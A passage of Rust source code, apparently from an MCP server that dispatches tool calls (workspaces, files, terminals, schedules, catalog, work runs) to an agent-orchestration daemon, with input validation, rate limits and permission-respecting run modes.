                    "Start an agent in it with agent_run and workspace_id \"{id}\"."
                ));
                Ok(Outcome {
                    text: out,
                    target: Some(id),
                })
            }
            "project_create" => {
                let a: ProjectCreateArgs = parse(args)?;
                may_delegate(c)?;
                let name = text("name", &a.name, 80)?;
                let group = project_group(a.group.as_deref())?;
                let description = opt_text("description", a.description.as_deref(), 4000)?;
                let branch = match a
                    .workspace_branch
                    .as_deref()
                    .map(str::trim)
                    .filter(|b| !b.is_empty())
                {
                    Some(b)
                        if !word(b, 60, b"-") || b.bytes().any(|ch| ch.is_ascii_uppercase()) =>
                    {
                        return Err(bad("`workspace_branch` is a-z, 0-9 and '-', up to 60"));
                    }
                    Some(b) => b.to_owned(),
                    None => "work-initial".to_owned(),
                };
                let if_exists = match a
                    .if_exists
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                {
                    None | Some("error") => "error",
                    Some("reuse") => "reuse",
                    Some(other) => {
                        return Err(bad(format!(
                            "`if_exists` is \"error\" or \"reuse\", not {other:?}"
                        )))
                    }
                };
                let mut body = json!({
                    "name": name,
                    "group": group,
                    "createWorkspace": a.create_workspace.unwrap_or(true),
                    "workspaceBranch": branch,
                    "ifExists": if_exists,
                });
                if let Some(d) = description {
                    body["description"] = json!(d);
                }
                let v = self.apost("/projects/init", &body).await?;
                let id = first_str(&v, &["projectId", "project/projectId", "project/id", "id"]);
                Ok(Outcome {
                    text: clip(&project_text(&v)),
                    target: if id.is_empty() { None } else { Some(id) },
                })
            }
            "workspace_diff" => {
                let a: DiffArgs = parse(args)?;
                let id = workspace_ref(&a.workspace_id)?;
                let mode = a.mode.unwrap_or(DiffMode::All).as_str();
                let only = a.path.as_deref().map(rel_path).transpose()?;
                let v = self
                    .aget(
                        &format!("/workspaces/{}/diff", seg(id)),
                        &[("mode", mode.to_owned())],
                    )
                    .await?;
                Ok(Outcome::text(diff_text(&v, mode, only.as_deref())))
            }
            "files_list" => {
                let a: FilesArgs = parse(args)?;
                let id = workspace_ref(&a.workspace_id)?;
                let path = a
                    .path
                    .as_deref()
                    .map(rel_path)
                    .transpose()?
                    .unwrap_or_default();
                let v = self
                    .aget(&format!("/workspaces/{}/files", seg(id)), &[("path", path)])
                    .await?;
                let mut out = format!("{}/\n", str_of(&v, "path"));
                for e in v["entries"].as_array().into_iter().flatten() {
                    if e["kind"] == "directory" {
                        out.push_str(&format!("- {}/\n", str_of(e, "name")));
                    } else {
                        out.push_str(&format!(
                            "- {} ({} B)\n",
                            str_of(e, "name"),
                            e["size"].as_u64().unwrap_or(0)
                        ));
                    }
                }
                Ok(Outcome::text(clip(&out)))
            }
            "file_read" => {
                let a: FileReadArgs = parse(args)?;
                let id = workspace_ref(&a.workspace_id)?;
                let path = rel_path(&a.path)?;
                if path.is_empty() {
                    return Err(bad("`path` names a file"));
                }
                let v = self
                    .aget(
                        &format!("/workspaces/{}/file", seg(id)),
                        &[("path", path.clone()), ("maxBytes", "2000000".into())],
                    )
                    .await?;
                if v["kind"] != "text" {
                    return Ok(Outcome::text(format!(
                        "{path} is not a text file ({}, {} bytes); not shown.",
                        str_of(&v, "mimeType"),
                        v["size"].as_u64().unwrap_or(0)
                    )));
                }
                let content = str_of(&v, "content");
                let total = content.chars().count();
                let from = a.offset.unwrap_or(0).min(total);
                let page: String = content.chars().skip(from).take(MAX_TEXT).collect();
                let end = from + page.chars().count();
                let mut out = format!("{path} (characters {from}-{end} of {total}):\n{page}");
                if end < total {
                    out.push_str(&format!("\n[more: call file_read again with offset {end}]"));
                }
                Ok(Outcome::text(out))
            }
            "permissions_list" => {
                let a: PermissionsArgs = parse(args)?;
                let q: &[(&str, String)] = if a.all == Some(true) {
                    &[("all", "true".into())]
                } else {
                    &[]
                };
                let v = self.aget("/permissions", q).await?;
                let list = v["permissions"].as_array().cloned().unwrap_or_default();
                let mut out = if list.is_empty() {
                    "No permission requests are waiting.".to_owned()
                } else {
                    let mut s = format!("{} permission request(s):\n", list.len());
                    for p in &list {
                        s.push_str(&permission_line(p));
                        s.push('\n');
                    }
                    s
                };
                out.push_str("\nThis list is read only. ");
                out.push_str(OWNER_ANSWERS);
                Ok(Outcome::text(clip(&out)))
            }
            "agents_providers" => {
                let _: NoArgs = parse(args)?;
                let v = self.capabilities().await?;
                Ok(Outcome::text(clip(&capabilities_text(&v, &self.app.cfg))))
            }
            "agents_usage" => {
                let _: NoArgs = parse(args)?;
                let agents = self.aget("", &[]).await?;
                // The live availability and limits: `/capabilities`, or `/providers`
                // wrapped the same way when the daemon is older.
                let caps = self.capabilities().await?;
                let providers = caps["providers"].as_array().cloned().unwrap_or_default();
                let mut out = usage_text(&agents, &Value::Array(providers));
                out.push_str(&availability_text(&caps));
                out.push_str(&limits_text(&caps, &self.app.cfg));
                // The queue's depth, from agentd's own list (left out when it has none).
                if let Ok(w) = self
                    .areq(Method::GET, "/work", &[], None, CALL_TIMEOUT)
                    .await
                {
                    out.push_str(&queue_text(&w));
                }
                // Schedules, from agentd's `/usage` (phase 6; left out on an older daemon).
                if let Ok(u) = self
                    .areq(Method::GET, "/usage", &[], None, CALL_TIMEOUT)
                    .await
                {
                    let n = |k: &str| u["schedules"][k].as_u64().unwrap_or(0);
                    out.push_str(&format!(
                        "Schedules: {} active, {} paused, {} completed.\n",
                        n("active"),
                        n("paused"),
                        n("completed")
                    ));
                }
                Ok(Outcome::text(out))
            }
            "terminal_list" => {
                let a: WorkspaceArgs = parse(args)?;
                let q: Vec<(&str, String)> = match a.workspace_id.as_deref() {
                    Some(w) => vec![("workspaceId", workspace_ref(w)?.to_owned())],
                    None => Vec::new(),
                };
                let v = self
                    .areq(Method::GET, "/terminals", &q, None, CALL_TIMEOUT)
                    .await
                    .map_err(|e| no_terminals(e, &[]))?;
                let list = v["terminals"].as_array().cloned().unwrap_or_default();
                if list.is_empty() {
                    return Ok(Outcome::text(
                        "No terminals you can use. You see the terminals of agents you started and of scripts you ran (script_start).".into(),
                    ));
                }
                let mut out = format!("{} terminal(s):\n", list.len());
                for t in &list {
                    out.push_str(&terminal_line(t));
                    out.push('\n');
                }
                Ok(Outcome::text(clip(&out)))
            }
            "terminal_read" => {
                let a: TerminalArgs = parse(args)?;
                let id = terminal_ref(&a.terminal_id)?;
                let n = a.lines.unwrap_or(200).clamp(1, 2000);
                let v = self
                    .areq(
                        Method::GET,
                        &format!("/terminals/{}/capture", seg(id)),
                        &[("start", format!("-{n}"))],
                        None,
                        CALL_TIMEOUT,
                    )
                    .await
                    .map_err(|e| no_terminals(e, &["TERMINAL_NOT_FOUND"]))?;
                let mut lines: Vec<&str> = v["lines"]
                    .as_array()
                    .into_iter()
                    .flatten()
                    .filter_map(Value::as_str)
                    .collect();
                while lines.last().is_some_and(|l| l.is_empty()) {
                    lines.pop();
                }
                let body = clip_tail(&lines.join("\n"), MAX_TEXT);
                Ok(Outcome {
                    text: format!(
                        "Terminal {id}, last {} line(s) of {}:\n{body}",
                        lines.len(),
                        v["totalLines"].as_u64().unwrap_or(0)
                    ),
                    target: Some(id.to_owned()),
                })
            }
            "terminal_send" => {
                let a: TerminalSendArgs = parse(args)?;
                let id = terminal_ref(&a.terminal_id)?;
                if a.keys.is_empty() || a.keys.chars().count() > 4000 {
                    return Err(bad("`keys` is 1 to 4000 characters"));
                }
                let body = json!({"keys": a.keys, "literal": a.literal.unwrap_or(false)});
                let v = self
                    .areq(
                        Method::POST,
                        &format!("/terminals/{}/input", seg(id)),
                        &[],
                        Some(&body),
                        CALL_TIMEOUT,
                    )
                    .await
                    .map_err(|e| no_terminals(e, &["TERMINAL_NOT_FOUND", "TERMINAL_EXITED"]))?;
                Ok(Outcome {
                    text: format!("Typed {} character(s) into terminal {id}. terminal_read shows what it printed.", v["keysSent"].as_u64().unwrap_or(0)),
                    target: Some(id.to_owned()),
                })
            }
            "scripts_list" => {
                let a: WorkspaceArgs = parse(args)?;
                let id = workspace_ref(
                    a.workspace_id
                        .as_deref()
                        .ok_or_else(|| bad("`workspace_id` is required"))?,
                )?;
                let v = self
                    .areq(
                        Method::GET,
                        &format!("/workspaces/{}/scripts", seg(id)),
                        &[],
                        None,
                        CALL_TIMEOUT,
                    )
                    .await
                    .map_err(|e| no_terminals(e, &["WORKSPACE_NOT_FOUND"]))?;
                let list = v["scripts"].as_array().cloned().unwrap_or_default();
                if list.is_empty() {
                    return Ok(Outcome::text(format!("Workspace {id} defines no scripts (paseo.json `scripts`, .lucina/agents.toml `[scripts.*]`).")));
                }
                let mut out = format!("{} script(s) in {id}:\n", list.len());
                for x in &list {
                    out.push_str(&script_line(x));
                    out.push('\n');
                }
                out.push_str("Services are opened by the owner in the Secretary app; their output is in terminal_read.");
                Ok(Outcome {
                    text: clip(&out),
                    target: Some(id.to_owned()),
                })
            }
            "script_start" | "script_stop" => {
                let a: ScriptArgs = parse(args)?;
                let id = workspace_ref(&a.workspace_id)?;
                let script = script_ref(&a.script)?;
                let verb = if name == "script_start" {
                    "start"
                } else {
                    "stop"
                };
                let v = self
                    .areq(
                        Method::POST,
                        &format!("/workspaces/{}/scripts/{}/{verb}", seg(id), seg(script)),
                        &[],
                        Some(&json!({})),
                        CALL_TIMEOUT,
                    )
                    .await
                    .map_err(|e| no_terminals(e, &["WORKSPACE_NOT_FOUND"]))?;
                let what = if verb == "start" {
                    "Started"
                } else {
                    "Stopped"
                };
                Ok(Outcome {
                    text: format!("{what} {script} in {id}:\n{}", script_line(&v)),
                    target: Some(format!("{id}/{script}")),
                })
            }
            "schedules_list" => {
                let _: NoArgs = parse(args)?;
                let v = match self
                    .areq(Method::GET, "/schedules", &[], None, CALL_TIMEOUT)
                    .await
                {
                    Err(e) if route_missing(&e, "SCHEDULE_NOT_FOUND") => {
                        return Err(bad(PHASE6_SCHEDULES))
                    }
                    r => r.map_err(refusal)?,
                };
                let list = v["schedules"].as_array().cloned().unwrap_or_default();
                let mut out = format!("{} schedule(s):\n", list.len());
                for s in &list {
                    out.push_str(&schedule_line(c, s));
                    out.push('\n');
                }
                Ok(Outcome::text(clip(&out)))
            }
            "schedule_add" => {
                let a: ScheduleAddArgs = parse(args)?;
                may_delegate(c)?;
                let cron = text("cron", &a.cron, 100)?;
                let provider = provider_id(&a.provider)?.to_owned();
                let prompt = text("prompt", &a.prompt, MAX_PROMPT_CHARS)?;
                // Each run is unattended: never a mode that skips the owner's permission answers.
                let mode = self.safe_mode(&provider, None).await?;
                let mut body = json!({"cron": cron, "provider": provider, "prompt": prompt, "labels": run_labels(c, None)?});
                if let Some(m) = mode {
                    body["modeId"] = json!(m);
                }
                if let Some(w) = a.workspace_id.as_deref().map(workspace_ref).transpose()? {
                    body["workspaceId"] = json!(w);
                }
                if let Some(p) = a.cwd.as_deref().map(|p| abs_path("cwd", p)).transpose()? {
                    body["cwd"] = json!(p);
                }
                if let Some(t) = opt_text("title", a.title.as_deref(), 120)? {
                    body["title"] = json!(t);
                }
                let v = match self
                    .areq(Method::POST, "/schedules", &[], Some(&body), CALL_TIMEOUT)
                    .await
                {
                    Err(e) if route_missing(&e, "SCHEDULE_NOT_FOUND") => {
                        return Err(bad(PHASE6_SCHEDULES))
                    }
                    r => r.map_err(refusal)?,
                };
                let id = str_of(&v, "id").to_owned();
                let next = v["nextRunAt"]
                    .as_str()
                    .map(|n| format!(", next run {n}"))
                    .unwrap_or_default();
                Ok(Outcome {
                    text: format!(
                        "Added schedule {id} ({}{next}).",
                        cadence_text(&v).unwrap_or_else(|| cron.to_owned())
                    ),
                    target: Some(id),
                })
            }
            "schedule_remove" => {
                let a: ScheduleArgs = parse(args)?;
                let id = a.schedule_id.trim();
                if !word(id, 64, b"-_") {
                    return Err(bad("`schedule_id` comes from schedules_list"));
                }
                let path = format!("/schedules/{}", seg(id));
                let s = match self.areq(Method::GET, &path, &[], None, CALL_TIMEOUT).await {
                    Err(e) if route_missing(&e, "SCHEDULE_NOT_FOUND") => {
                        return Err(bad(PHASE6_SCHEDULES))
                    }
                    r => r.map_err(refusal)?,
                };
                if !may_change_schedule(c, &s) {
                    return Err(bad(
                        "That schedule was not created by this connection, so it can't change it. The owner can, in the Secretary app.",
                    ));
                }
                self.areq(Method::DELETE, &path, &[], None, CALL_TIMEOUT)
                    .await
                    .map_err(refusal)?;
                Ok(Outcome {
                    text: format!("Removed schedule {id}."),
                    target: Some(id.to_owned()),
                })
            }
            "catalog_get" => {
                let a: CatalogGetArgs = parse(args)?;
                let id = catalog_id(&a.id)?;
                let c = self
                    .aget(&format!("/catalog/components/{}", seg(id)), &[])
                    .await?;
                Ok(Outcome {
                    text: clip(&component_text(&c)),
                    target: Some(id.to_owned()),
                })
            }
            "catalog_impact" => {
                let a: CatalogImpactArgs = parse(args)?;
                if a.ids.is_empty() || a.ids.len() > 20 {
                    return Err(bad("`ids` takes 1-20 component ids"));
                }
                let ids = a
                    .ids
                    .iter()
                    .map(|i| catalog_id(i))
                    .collect::<Result<Vec<_>, _>>()?;
                let v = self
                    .aget(&format!("/catalog/impact/{}", seg(&ids.join(","))), &[])
                    .await?;
                Ok(Outcome::text(clip(&impact_text(&v))))
            }
            "catalog_health" => {
                let a: CatalogHealthArgs = parse(args)?;
                let Some(id) = a.id.as_deref().map(catalog_id).transpose()? else {
                    if a.live == Some(true) {
                        return Err(bad("live needs an id: it rescans that component's host"));
                    }
                    let v = self.aget("/catalog/status", &[]).await?;
                    return Ok(Outcome::text(clip(&status_text(&v))));
                };
                let mut q = vec![("id", id.to_owned())];
                let mut timeout = CALL_TIMEOUT;
                if a.live == Some(true) {
                    q.push(("live", "true".into()));
                    timeout = Duration::from_secs(160);
                }
                let v = self
                    .areq(Method::GET, "/catalog/health", &q, None, timeout)
                    .await
                    .map_err(refusal)?;
                let s = &v["status"];
                let by = join_ids(&s["impacted_by"]);
                let mut out = format!(
                    "{id}: {} (own check {}, since {}; scan {}){}\n",
                    str_of(s, "effective"),
                    str_of(s, "level"),
                    str_of(s, "since"),
                    str_of(&v, "generated_at"),
                    if by.is_empty() {
                        String::new()
                    } else {
                        format!(", because of {by}")
                    }
                );
                out.push_str(&finding_lines(&s["findings"]));
                Ok(Outcome {
                    text: clip(&out),
                    target: Some(id.to_owned()),
                })
            }
            "catalog_drift" => {
                let v = self.aget("/catalog/drift", &[]).await?;
                Ok(Outcome::text(clip(&drift_text(&v))))
            }
            // The id ledger: an MCP caller mints a run, a change or a finding and reads the rest.
            "id_new" => {
                let a: IdNewArgs = parse(args)?;
                let title = text("title", &a.title, 200)?;
                let mut body = json!({"kind": a.kind.as_str(), "title": title});
                if let Some(l) = a.lead.as_deref().map(str::trim).filter(|l| !l.is_empty()) {
                    body["lead"] = json!(lead_ref(l)?);
                }
                if let Some(r) = a.area.as_deref().map(str::trim).filter(|r| !r.is_empty()) {
                    body["area"] = json!(id_ref(r)?);
                }
                if let Some(refs) = a.refs.as_ref().filter(|r| !r.is_empty()) {
                    if refs.len() > 20 {
                        return Err(bad("`refs` is up to 20 entries"));
                    }
                    body["refs"] = json!(refs
                        .iter()
                        .map(|r| text("refs", r, 300))
                        .collect::<Result<Vec<_>, _>>()?);
                }
                if a.kind != IdKind::Finding && body.get("lead").is_none() {
                    return Err(bad(
                        "A run and a change say which lead they belong to (`lead`, e.g. TM).",
                    ));
                }
                if a.kind == IdKind::Finding && body.get("area").is_none() {
                    return Err(bad(
                        "A finding says in which area it was found (`area`, e.g. LA-A01).",
                    ));
                }
                let row = self.apost("/ids", &body).await?;
                let id = str_of(&row, "id").to_owned();
                Ok(Outcome {
                    text: clip(&format!(
                        "Minted {} {}:\n{}",
                        a.kind.as_str(),
                        id,
                        id_text(&row)
                    )),
                    target: Some(id),
                })
            }
            "id_list" => {
                let a: IdListArgs = parse(args)?;
                let mut q: Vec<(&str, String)> = Vec::new();
                for (k, v) in [
                    ("lead", a.lead.as_deref()),
                    ("kind", a.kind.as_deref()),
                    ("state", a.state.as_deref()),
                    ("q", a.q.as_deref()),
                ] {
                    if let Some(v) = v.map(str::trim).filter(|v| !v.is_empty()) {
                        q.push((k, v.to_owned()));
                    }
                }
                let v = self.aget("/ids", &q).await?;
                Ok(Outcome::text(clip(&ids_text(&v))))
            }
            "id_trace" => {
                let a: IdArgs = parse(args)?;
                let id = id_ref(&a.id)?;
                let v = self.aget(&format!("/ids/{}/trace", seg(&id)), &[]).await?;
                Ok(Outcome {
                    text: clip(&trace_text(&v)),
                    target: Some(id),
                })
            }
            // The merge/deploy pipeline.
            "pipeline_board" => {
                let _: NoArgs = parse(args)?;
                let v = self.aget("/pipeline/board", &[]).await?;
                Ok(Outcome::text(clip(&board_text(&v))))
            }
            "pipeline_task_start" => {
                let a: PipelineTaskStartArgs = parse(args)?;
                may_delegate(c)?;
                let title = text("title", &a.title, 200)?;
                let mut body = json!({"title": title, "owner": format!("mcp:{}", c.name)});
                if let Some(r) = opt_text("repo", a.repo.as_deref(), 1024)? {
                    if !r.starts_with('/') && !word(&r, 80, b"-_.") {
                        return Err(bad(
                            "`repo` is a repository name or an absolute path on nezopt",
                        ));
                    }
                    body["repo"] = json!(r);
                }
                if let Some(b) = a.branch.as_deref().map(str::trim).filter(|b| !b.is_empty()) {
                    if !word(b, 60, b"-") || b.bytes().any(|ch| ch.is_ascii_uppercase()) {
                        return Err(bad("`branch` is a-z, 0-9 and '-', up to 60"));
                    }
                    body["branch"] = json!(b);
                }
                let v = self.apost("/pipeline/tasks", &body).await?;
                let w = &v["workspace"];
                let out = format!(
                    "Started the task {} on branch {} in {} (workspace {}). work_start or agent_run puts a worker in it.\n",
                    oneline(str_of(&v["task"], "title"), 160),
                    str_of(w, "branch"),
                    str_of(w, "cwd"),
                    str_of(w, "workspaceId"),
                );
                Ok(Outcome {
                    text: clip(&out),
                    target: Some(str_of(w, "workspaceId").to_owned()),
                })
            }
            // Work runs: a free lane only (qoder, auto or qwen), in a worktree agentd
            // manages, and never a verify command.
            "work_start" => {
                let a: WorkStartArgs = parse(args)?;
                may_delegate(c)?;
                let spec = text("spec", &a.spec, MAX_PROMPT_CHARS)?;
                let lead = lead_ref(&a.lead)?;
                let change = id_ref(&a.change)?;
                let workspace = match (
                    a.workspace.as_deref().map(str::trim).filter(|w| !w.is_empty()),
                    a.workspace_id.as_deref().map(str::trim).filter(|w| !w.is_empty()),
                ) {
                    (Some(w), None) => abs_path("workspace", w)?,
                    (None, Some(id)) => self.workspace_cwd(workspace_ref(id)?).await?,
                    (Some(_), Some(_)) => return Err(bad("Give `workspace` or `workspace_id`, not both.")),
                    (None, None) => return Err(bad(
                        "Say which worktree it works in: `workspace_id` (workspaces_list, workspace_create) or an absolute `workspace`.",
                    )),
                };
                let lane = work_lane(a.lane.as_deref())?;
                // Validate every optional argument before the hourly run budget is reserved
                // (LA-C156, N10): a malformed `host`, `expect` or `title` must not consume a
                // run the caller never got, so nothing here can fail after `reserve`.
                let mut body = json!({
                    "lead": lead,
                    "change": change,
                    "spec": spec,
                    "workspace": workspace,
                    "lane": lane,
                });
                if let Some(h) = a.host.as_deref().map(str::trim).filter(|h| !h.is_empty()) {
                    if !word(h, 32, b"-_") || h.bytes().any(|ch| ch.is_ascii_uppercase()) {
                        return Err(bad(
                            "`host` is a host name from the board: nezopt, surya or s20",
                        ));
                    }
                    body["host"] = json!(h);
                }
                if let Some(e) = opt_text("expect", a.expect.as_deref(), 512)? {
                    body["expect"] = json!(rel_path(&e)?);
                }
                if let Some(t) = opt_text("title", a.title.as_deref(), 120)? {
                    body["title"] = json!(t);
                }
                if let Some(cost) = a.cost {
                    body["cost"] = json!(cost.as_str());
                }
                let cfg = &self.app.cfg;
                if !self.app.agents.reserve(&c.id, cfg.agents_runs_per_hour) {
                    return Err(bad(format!(
                        "This connection started {} runs in the last hour, the limit. Try later.",
                        cfg.agents_runs_per_hour
                    )));
                }
                let job = match self.apost("/work", &body).await {
                    Ok(j) => j,
                    Err(e) => {
                        self.app.agents.release(&c.id);
                        return Err(e);
                    }
                };
                let id = str_of(&job, "id").to_owned();
                let lane_note = match lane.as_str() {
                    "qoder" => " on the free qoder lane",
                    "qwen" => " on the local Qwen lane, one run at a time",
                    _ => " on the lane agentd picked, free providers only",
                };
                Ok(Outcome {
                    text: clip(&format!(
                        "Started the {lane} run {id}{lane_note}. agentd narrows every MCP run: no verify command, no chain, only a worktree it manages. work_wait follows it, work_show gives its detail, work_logs reads its log.\n{}",
                        work_text(&job)
                    )),
                    target: Some(id),
                })
            }
            "work_list" => {
                let a: WorkListArgs = parse(args)?;
                let mut q: Vec<(&str, String)> = Vec::new();
                if let Some(l) = a.lead.as_deref().map(str::trim).filter(|l| !l.is_empty()) {
                    q.push(("lead", lead_ref(l)?));
                }
                if let Some(d) = a.direct {
                    q.push(("direct", d.to_string()));
                }
                if let Some(o) = a.old {
                    q.push(("old", o.to_string()));
                }
                let v = self.aget("/work", &q).await?;
                Ok(Outcome::text(clip(&work_list_text(&v))))
            }
            "work_show" => {
                let a: WorkArgs = parse(args)?;
                let id = work_ref(&a.job_id)?;
                let v = self.aget(&format!("/work/{}", seg(&id)), &[]).await?;
                Ok(Outcome {
                    text: clip(&work_text(&v)),
                    target: Some(id),
                })
            }
            "work_logs" => {
                let a: WorkLogsArgs = parse(args)?;
                let id = work_ref(&a.job_id)?;
                let tail = a.tail.unwrap_or(200).clamp(1, 1000);
                let q = [("tail", tail.to_string())];
                let v = match self
                    .areq(
                        Method::GET,
                        &format!("/work/{}/logs", seg(&id)),
                        &q,
                        None,
                        CALL_TIMEOUT,
                    )
                    .await
                {
                    Ok(v) => v,
                    // An older daemon keeps no per-run log route: the run itself says where its log is.
                    Err(e) if route_missing(&e, "WORK_NOT_FOUND") => {
                        let j = self.aget(&format!("/work/{}", seg(&id)), &[]).await?;
                        return Ok(Outcome {
                            text: format!(
                                "This daemon has no log route for a work run yet; work_show gives its state:\n{}",
                                work_text(&j)
                            ),
                            target: Some(id),
                        });
                    }
                    Err(e) => return Err(refusal(e)),
                };
                Ok(Outcome {
                    text: work_logs_text(&v, tail),
                    target: Some(id),
                })
            }
            "work_wait" => {
                let a: WorkWaitArgs = parse(args)?;
                let id = work_ref(&a.job_id)?;
                let secs = wait_secs(a.wait_seconds, 45).max(1);
                let v = self
                    .areq(
                        Method::POST,
                        &format!("/work/{}/wait", seg(&id)),
                        &[],
                        Some(&json!({"timeoutSecs": secs})),
                        Duration::from_secs(secs + 20),
                    )
                    .await
                    .map_err(refusal)?;
                Ok(Outcome {
                    text: clip(&work_text(&v)),
                    target: Some(id),
                })
            }
            _ => Err(crate::tools::unknown_tool(name)),
        }
    }
}

/// Token use of the agents' last turns, by provider, and the providers.
fn usage_text(agents: &Value, providers: &Value) -> String {
    let mut by: BTreeMap<String, (u64, u64, u64, u64, f64)> = BTreeMap::new();
    for a in agents["agents"].as_array().into_iter().flatten() {
        let e = by.entry(str_of(a, "provider").to_owned()).or_default();
        e.0 += 1;
        if matches!(str_of(a, "status"), "running" | "initializing") {
            e.1 += 1;
        }
        let u = &a["lastUsage"];
        e.2 += u["inputTokens"].as_u64().unwrap_or(0);
        e.3 += u["outputTokens"].as_u64().unwrap_or(0);
        e.4 += u["totalCostUsd"]
            .as_f64()
            .or_else(|| u["costUsd"].as_f64())
            .unwrap_or(0.0);
    }
    let mut out = String::from("Current agents by provider (tokens are each agent's last turn):\n");
    if by.is_empty() {
        out.push_str("- none\n");
    }
    for (p, (n, running, i, o, cost)) in &by {
        out.push_str(&format!(
            "- {p}: {n} agent(s), {running} running, {i} input / {o} output tokens"
        ));
        if *cost > 0.0 {
            out.push_str(&format!(", ${cost:.2}"));
        }
        out.push('\n');
    }
    let ids: Vec<String> = providers
        .as_array()
        .into_iter()
        .flatten()
        .filter_map(|p| p["id"].as_str())
        .map(|id| {
            if UNSUPERVISED.contains(&id) {
                format!("{id} (not from the MCP)")
            } else {
                id.to_owned()
            }
        })
        .collect();
    out.push_str(&format!("Providers: {}.\n", ids.join(", ")));
    out
}

/// The aliases `/capabilities` reports: `{"qwen": "lucinacode"}`, a list of them, or
/// [`DEFAULT_ALIASES`] when the daemon does not spell them out.
fn alias_text(v: &Value) -> String {
    if let Some(o) = v["aliases"].as_object().filter(|o| !o.is_empty()) {
        let a: Vec<String> = o
            .iter()
            .map(|(k, val)| format!("{k} -> {}", val.as_str().unwrap_or("?")))
            .collect();
        return a.join(", ");
    }
    let a: Vec<String> = v["aliases"]
        .as_array()
        .into_iter()
        .flatten()
        .filter_map(|e| {
            let from = first_str(e, &["alias", "from", "name"]);
            let to = first_str(e, &["provider", "to", "id"]);
            (!from.is_empty() && !to.is_empty()).then(|| format!("{from} -> {to}"))
        })
        .collect();
    if a.is_empty() {
        DEFAULT_ALIASES.to_owned()
    } else {
        a.join(", ")
    }
}

/// One provider, as `agents_providers` lists it: its id, label, the availability
/// agentd reports right now, whether the MCP may use it, where its executable is and
/// how many runs it takes at once.
fn provider_line(p: &Value) -> String {
    let id = str_of(p, "id").to_owned();
    let mut out = format!("- {id}");
    if let Some(l) = p["label"].as_str().filter(|l| !l.is_empty()) {
        out.push_str(&format!(" · {l}"));
    }
    let status = first_str(p, &["availabilityStatus", "availability", "status"]);
    if !status.is_empty() {
        out.push_str(&format!(" · {status}"));
    }
    if UNSUPERVISED.contains(&id.as_str()) {
        out.push_str(" · not from the MCP: it has no permission prompts");
        return out;
    }
    if let Some(mcp) = p["mcpSupported"].as_bool() {
        out.push_str(&format!(" · MCP {}", if mcp { "yes" } else { "no" }));
    }
    if let Some(e) = p["executablePath"].as_str().filter(|e| !e.is_empty()) {
        out.push_str(&format!(" · {e}"));
    }
    let active = p["activeAgents"]
        .as_u64()
        .or_else(|| p["active"].as_u64())
        .or_else(|| p["running"].as_u64());
    let max = p["maxConcurrent"].as_u64().or_else(|| p["max"].as_u64());
    match (active, max) {
        (Some(a), Some(m)) => out.push_str(&format!(" · {a}/{m} at once")),
        (Some(a), None) => out.push_str(&format!(" · {a} running")),
        _ => {}
    }
    let model = first_str(p, &["model", "defaultModelId"]);
    if !model.is_empty() {
        out.push_str(&format!(" · model {model}"));
    }
    let b = &p["breaker"];
    if matches!(b["state"].as_str(), Some("open") | Some("half-open")) {
        out.push_str(&format!(" · breaker {}", str_of(b, "state")));
        if let Some(s) = b["since"].as_str().filter(|s| !s.is_empty()) {
            out.push_str(&format!(" since {s}"));
        }
        if let Some(u) = b["until"].as_str().filter(|u| !u.is_empty()) {
            out.push_str(&format!(" until {u}"));
        }
        if let Some(d) = b["detail"].as_str().filter(|d| !d.is_empty()) {
            out.push_str(&format!(" ({})", oneline(d, 160)));
        }
    }
    out
}

/// One scheduler lane. A lane is what a work run waits for, not a provider you talk to.
fn lane_line(l: &Value) -> String {
    let mut out = format!("- {}", first_str(l, &["name", "id"]));
    let model = first_str(l, &["model", "defaultModelId"]);
    if !model.is_empty() {
        out.push_str(&format!(" · model {model}"));
    }
    if let Some(e) = l["exclusive"].as_bool() {
        out.push_str(&format!(
            " · {}",
            if e {
                "exclusive, one run at a time"
            } else {
                "shared"
            }
        ));
    }
    let st = first_str(l, &["status", "state"]);
    if !st.is_empty() {
        out.push_str(&format!(" · {st}"));
    }
    if let Some(ms) = l["cooldownMs"].as_u64() {
        out.push_str(&format!(" · cooldown {} s", ms / 1000));
    } else if let Some(s) = l["cooldownSecs"].as_u64() {
        out.push_str(&format!(" · cooldown {s} s"));
    }
    if let Some(u) = l["cooldownUntil"].as_str().filter(|u| !u.is_empty()) {
        out.push_str(&format!(" · cooldown until {u}"));
    }
    if let Some(r) = l["cooldownReason"].as_str().filter(|r| !r.is_empty()) {
        out.push_str(&format!(" ({})", oneline(r, 160)));
    }
    out
}

/// One host work can run on (nezopt, surya, s20).
fn host_line(h: &Value) -> String {
    let mut out = format!("- {}", first_str(h, &["name", "host", "id"]));
    match h["online"].as_bool().or_else(|| h["up"].as_bool()) {
        Some(true) => out.push_str(" · online"),
        Some(false) => out.push_str(" · offline"),
        None => {
            let s = first_str(h, &["state", "status"]);
            if !s.is_empty() {
                out.push_str(&format!(" · {s}"));
            }
        }
    }
    if let Some(r) = h["runs"].as_u64() {
        out.push_str(&format!(" · {r} run(s)"));
        if let Some(m) = h["maxRuns"].as_u64() {
            out.push_str(&format!(" of {m}"));
        }
    }
    let tools = join_ids(&h["tools"]);
    if !tools.is_empty() {
        out.push_str(&format!(" · tools {tools}"));
    }
    out
}

/// The concurrency and rate limits: this server's per-token budget, then the
/// daemon's own (whatever `/capabilities` reports).
fn limits_text(v: &Value, cfg: &Config) -> String {
    let mut out = format!(
        "Limits: this connection may have {} agents running and start {} runs per hour.\n",
        cfg.agents_max_running, cfg.agents_runs_per_hour
    );
    let l = &v["limits"];
    let mut parts: Vec<String> = Vec::new();
    for k in [
        "maxAgentsPerCaller",
        "maxQueuedPerCaller",
        "maxAgentsHost",
        "activeAgents",
        "queuedAgents",
        "qoderMaxConcurrent",
        "qwenMaxConcurrent",
        "laneLightSlots",
        "laneBuildSlots",
    ] {
        if let Some(n) = l[k].as_u64() {
            parts.push(format!("{k} {n}"));
        }
    }
    if !parts.is_empty() {
        out.push_str(&format!("The daemon: {}.\n", parts.join(", ")));
    }
    out
}

/// The providers that are not available right now, for `agents_usage`.
fn availability_text(v: &Value) -> String {
    let bad: Vec<String> = v["providers"]
        .as_array()
        .into_iter()
        .flatten()
        .filter_map(|p| {
            let st = first_str(p, &["availabilityStatus", "status"]);
            (!st.is_empty() && st != "available").then(|| format!("{} ({st})", str_of(p, "id")))
        })
        .collect();
    if bad.is_empty() {
        return String::new();
    }
    format!("Not available right now: {}.\n", bad.join(", "))
}

/// The work queue's depth: how many runs agentd has going and how many wait.
fn queue_text(v: &Value) -> String {
    let jobs = v["jobs"].as_array().cloned().unwrap_or_default();
    let running = jobs
        .iter()
